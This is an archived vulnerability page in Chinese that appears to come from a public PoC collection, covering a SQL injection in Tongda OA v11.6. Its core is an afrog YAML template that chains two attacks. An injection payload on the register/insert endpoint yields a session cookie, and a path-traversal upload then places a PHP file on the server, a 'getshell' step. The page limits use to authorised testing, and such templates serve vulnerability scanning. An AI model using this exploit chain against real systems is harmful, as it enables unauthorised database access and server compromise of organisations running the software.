---
title: 'tongda-insert-sql-inject-getshell: 通达OA v11.6 insert SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 通达
product: 通达OA v11.6
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tongda-insert-sql-inject-getshell.yaml
biupoc_url: https://poc.biu.life/ti/a1HAEqcxM28tGs9-7n_iu0wkQ9BfyB_AbMfoEr0FTgFddh0yJp-6oarF4f9TIYZCr9ODjdsy8WyzB-THKtAA0Viz34mCxCLRqNMUE4Zm1A5tN7Vqj_dSQB0srjQ
references:
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.6%20insert%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://github.com/ax1sX/SecurityList/blob/main/Other_OA/%E9%80%9A%E8%BE%BEOA.md
- https://blog.csdn.net/xuandao_ahfengren/article/details/141156504
- https://www.ddpoc.com/DVB-2023-4074.html
- https://rivers.chaitin.cn/blog/cq949d10lnechd242ph0
- https://www.cnblogs.com/yuzly/p/13690737.html
- https://cloud.tencent.com/developer/article/2288066
---

# tongda-insert-sql-inject-getshell: 通达OA v11.6 insert SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/a1HAEqcxM28tGs9-7n_iu0wkQ9BfyB_AbMfoEr0FTgFddh0yJp-6oarF4f9TIYZCr9ODjdsy8WyzB-THKtAA0Viz34mCxCLRqNMUE4Zm1A5tN7Vqj_dSQB0srjQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：通达OA v11.6
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

通达OA v11.6 insert参数包含SQL注入漏洞，攻击者通过漏洞可获取数据库敏感信息app="TDXK-通达OA"发送请求包判断漏洞 /general/document/index.php/recv/register/insert 返回302则是存在漏洞，返回500则不存在

## PoC

```yaml
id: tongda-insert-sql-inject-getshell

info:
  name: 通达OA v11.6 insert SQL注入漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |
    通达OA v11.6 insert参数包含SQL注入漏洞，攻击者通过漏洞可获取数据库敏感信息
    app="TDXK-通达OA"
    发送请求包判断漏洞 /general/document/index.php/recv/register/insert 返回302则是存在漏洞，返回500则不存在
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.6%20insert%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
    - https://blog.csdn.net/weixin_39779975/article/details/111091529


set:
  filename: randomLowercase(8) + ".php"
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /general/document/index.php/recv/register/insert
      body: |
        title)values("'"^exp(if(ascii(substr(MOD(5,2),1,1))<128,1,710)))# =1&_SERVER=
    expression: response.status == 302 && response.headers["set-cookie"].contains("PHPSESSID=")
    output:
      search: '"PHPSESSID=(?P<mycookie>.*?);".bsubmatch(response.raw_header)'
      mycookie: search["mycookie"]
  r1:
    request:
      method: POST
      path: /general/data_center/utils/upload.php?action=upload&filetype=nmsl&repkid=/.%3C%3E./.%3C%3E./.%3C%3E./
      headers:
        Cookie: "PHPSESSID={{mycookie}};_SERVER="
        Content-Type: "multipart/form-data; boundary=WebKitFormBoundary{{rboundary}}"
      body: "\
        --WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"FILE1\"; filename=\"{{filename}}\"\r\n\
        \r\n\
        <?php echo \"a1f1r1o1g1\";?>\r\n\
        --WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.body.bcontains(bytes(filename))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_tongda-insert-sql-inject-getshell-通达oa-v11-6-insert-sql注入漏洞.yaml`](../../pocs/2025/2025_tongda-insert-sql-inject-getshell-通达oa-v11-6-insert-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tongda-insert-sql-inject-getshell.yaml
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.6%20insert%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://github.com/ax1sX/SecurityList/blob/main/Other_OA/%E9%80%9A%E8%BE%BEOA.md
- https://blog.csdn.net/xuandao_ahfengren/article/details/141156504
- https://www.ddpoc.com/DVB-2023-4074.html
- https://rivers.chaitin.cn/blog/cq949d10lnechd242ph0
- https://www.cnblogs.com/yuzly/p/13690737.html
- https://cloud.tencent.com/developer/article/2288066
